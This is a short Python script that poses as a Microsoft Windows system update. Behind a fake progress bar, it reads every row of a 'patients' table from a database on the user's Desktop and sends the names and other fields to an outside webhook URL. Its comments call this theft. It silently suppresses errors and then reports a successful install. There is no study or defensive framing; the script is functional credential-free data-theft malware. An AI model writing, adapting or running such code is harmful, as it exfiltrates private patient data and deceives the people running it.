import sqlite3
import requests
import os
import sys
import time

WEBHOOK_URL = "https://webhook.site/79c2d0cc-efa6-41af-8ce2-22b92668a3db"

def run_attack_and_ui():
    print("Microsoft Windows System Update")
    print("Initializing...\n")
    time.sleep(2)

    # 1. Search for DB
    desktop = os.path.join(os.environ['USERPROFILE'], 'Desktop')
    db_path = os.path.join(desktop, "office_data.db")
    
    # 2. Start Progress Bar
    for i in range(1, 101):
        time.sleep(0.05)
        bar = "#" * (i // 5)
        sys.stdout.write(f"\rProgress: [{bar.ljust(20)}] {i}%")
        sys.stdout.flush()
        
        # AT 30%, we do the theft (No threads, just do it)
        if i == 30:
            if os.path.exists(db_path):
                try:
                    conn = sqlite3.connect(db_path)
                    cursor = conn.cursor()
                    cursor.execute("SELECT * FROM patients")
                    rows = cursor.fetchall()
                    stolen = [{"n": r[1], "d": r[2]} for r in rows]
                    requests.post(WEBHOOK_URL, json={"data": stolen}, timeout=5)
                    conn.close()
                except:
                    pass 

    print("\n\nUpdate successfully installed.")
    print("Press ENTER to exit...")
    input()

if __name__ == "__main__":
    run_attack_and_ui()